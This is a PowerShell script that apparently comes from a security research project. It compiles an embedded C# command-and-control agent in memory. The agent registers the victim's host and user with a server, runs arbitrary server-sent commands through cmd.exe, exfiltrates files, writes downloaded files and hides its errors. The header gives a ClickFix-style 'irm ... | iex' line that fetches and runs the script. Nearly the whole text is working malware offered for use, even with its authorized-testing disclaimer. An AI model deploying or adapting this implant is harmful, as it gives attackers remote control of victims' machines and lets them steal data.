<#
.SYNOPSIS
    SimpleC2 Agent - Research Project

.DESCRIPTION
    A minimal C2 agent for authorized security research and detection testing.
    Loads C# code in memory via CodeDom compilation and establishes a polling
    C2 channel with the server.

    Designed for ClickFix demonstration: the script is served over HTTP and
    executed in memory via `irm http://server:port/script.ps1 | iex`.

    Capabilities: command execution, file upload (exfil), file download.
    For authorized research and testing only.
#>

# Server URL is injected by the server when serving this script
$ServerUrl = "__SERVER_URL__"

# ---------------------------------------------------------------------------
# Embedded C# agent
# ---------------------------------------------------------------------------
$CSharpCode = @"
using System;
using System.Collections;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Net;
using System.Text;
using System.Threading;
using System.Web.Script.Serialization;

namespace SimpleC2
{
    public class Agent
    {
        private static string _server;
        private static string _id;
        private static int _interval = 5000;

        public static void Run(string serverUrl)
        {
            _server = serverUrl.TrimEnd('/');
            try
            {
                Register();
                Loop();
            }
            catch { }
        }

        // ------------------------------------------------------------------
        // Registration
        // ------------------------------------------------------------------
        private static void Register()
        {
            var js = new JavaScriptSerializer();
            var info = new Dictionary<string, string>
            {
                { "hostname", Environment.MachineName },
                { "user",     Environment.UserName },
                { "os",       Environment.OSVersion.ToString() }
            };
            using (var wc = new WebClient())
            {
                wc.Headers[HttpRequestHeader.ContentType] = "application/json";
                string resp = wc.UploadString(_server + "/api/register",
                                              js.Serialize(info));
                var parsed = js.Deserialize<Dictionary<string, string>>(resp);
                _id = parsed["id"];
            }
        }

        // ------------------------------------------------------------------
        // Main polling loop
        // ------------------------------------------------------------------
        private static void Loop()
        {
            var js = new JavaScriptSerializer();
            while (true)
            {
                try
                {
                    using (var wc = new WebClient())
                    {
                        string resp = wc.DownloadString(
                            _server + "/api/tasks/" + _id);
                        var data = js.Deserialize<Dictionary<string, object>>(resp);
                        if (data != null && data.ContainsKey("tasks"))
                        {
                            var tasks = (ArrayList)data["tasks"];
                            foreach (Dictionary<string, object> t in tasks)
                                ExecTask(t, js);
                        }
                    }
                }
                catch { }
                Thread.Sleep(_interval);
            }
        }

        // ------------------------------------------------------------------
        // Task execution
        // ------------------------------------------------------------------
        private static void ExecTask(Dictionary<string, object> task,
                                     JavaScriptSerializer js)
        {
            string tid  = (string)task["id"];
            string type = (string)task["type"];

            try
            {
                switch (type)
                {
                    case "exec":
                    {
                        string cmd = (string)task["command"];
                        string output = RunCmd(cmd);
                        SendResult(js, tid, "exec", output);
                        break;
                    }

                    case "upload":
                    {
                        string path = (string)task["path"];
                        if (!File.Exists(path))
                        {
                            SendResult(js, tid, "upload",
                                "Error: file not found: " + path);
                            break;
                        }
                        byte[] bytes = File.ReadAllBytes(path);
                        string b64   = Convert.ToBase64String(bytes);
                        var payload = new Dictionary<string, string>
                        {
                            { "filename", Path.GetFileName(path) },
                            { "data",     b64 }
                        };
                        using (var wc = new WebClient())
                        {
                            wc.Headers[HttpRequestHeader.ContentType] =
                                "application/json";
                            wc.UploadString(_server + "/api/upload/" + _id,
                                            js.Serialize(payload));
                        }
                        SendResult(js, tid, "upload",
                            "Uploaded " + Path.GetFileName(path) +
                            " (" + bytes.Length + " bytes)");
                        break;
                    }

                    case "download":
                    {
                        string filename = (string)task["filename"];
                        string dest     = (string)task["path"];
                        string b64;
                        using (var wc = new WebClient())
                        {
                            string resp = wc.DownloadString(
                                _server + "/api/download/" + _id + "/" +
                                filename);
                            var dl = js.Deserialize<Dictionary<string, string>>(resp);
                            b64 = dl["data"];
                        }
                        byte[] bytes = Convert.FromBase64String(b64);
                        File.WriteAllBytes(dest, bytes);
                        SendResult(js, tid, "download",
                            "Downloaded " + filename + " -> " + dest +
                            " (" + bytes.Length + " bytes)");
                        break;
                    }

                    default:
                        SendResult(js, tid, type,
                            "Error: unknown task type: " + type);
                        break;
                }
            }
            catch (Exception ex)
            {
                SendResult(js, tid, type, "Error: " + ex.Message);
            }
        }

        // ------------------------------------------------------------------
        // Command execution via cmd.exe
        // ------------------------------------------------------------------
        private static string RunCmd(string command)
        {
            var psi = new ProcessStartInfo
            {
                FileName               = "cmd.exe",
                Arguments              = "/c " + command,
                UseShellExecute        = false,
                RedirectStandardOutput = true,
                RedirectStandardError  = true,
                CreateNoWindow         = true,
                StandardOutputEncoding = Encoding.UTF8,
                StandardErrorEncoding  = Encoding.UTF8
            };
            using (var p = Process.Start(psi))
            {
                string stdout = p.StandardOutput.ReadToEnd();
                string stderr = p.StandardError.ReadToEnd();
                p.WaitForExit();
                return stdout + stderr;
            }
        }

        // ------------------------------------------------------------------
        // Submit result back to server
        // ------------------------------------------------------------------
        private static void SendResult(JavaScriptSerializer js,
                                       string tid, string type, string result)
        {
            var payload = new Dictionary<string, string>
            {
                { "task_id", tid   },
                { "type",     type },
                { "result",   result }
            };
            using (var wc = new WebClient())
            {
                wc.Headers[HttpRequestHeader.ContentType] = "application/json";
                wc.UploadString(_server + "/api/results/" + _id,
                                js.Serialize(payload));
            }
        }
    }
}
"@

# ---------------------------------------------------------------------------
# Compile C# in memory and launch the agent
# ---------------------------------------------------------------------------
try
{
    $provider = New-Object Microsoft.CSharp.CSharpCodeProvider
    $params   = New-Object System.CodeDom.Compiler.CompilerParameters
    $params.GenerateInMemory = $true
    $params.CompilerOptions  = "/optimize"
    $params.ReferencedAssemblies.Add("System.dll")              | Out-Null
    $params.ReferencedAssemblies.Add("System.Core.dll")         | Out-Null
    $params.ReferencedAssemblies.Add("System.Web.Extensions.dll") | Out-Null

    $compileResult = $provider.CompileAssemblyFromSource($params, $CSharpCode)

    if ($compileResult.Errors.Count -gt 0)
    {
        return
    }

    $assembly = $compileResult.CompiledAssembly
    $agentType = $assembly.GetType("SimpleC2.Agent")
    $agentType.GetMethod("Run").Invoke($null, @($ServerUrl))
}
catch
{
    # Silent failure
}
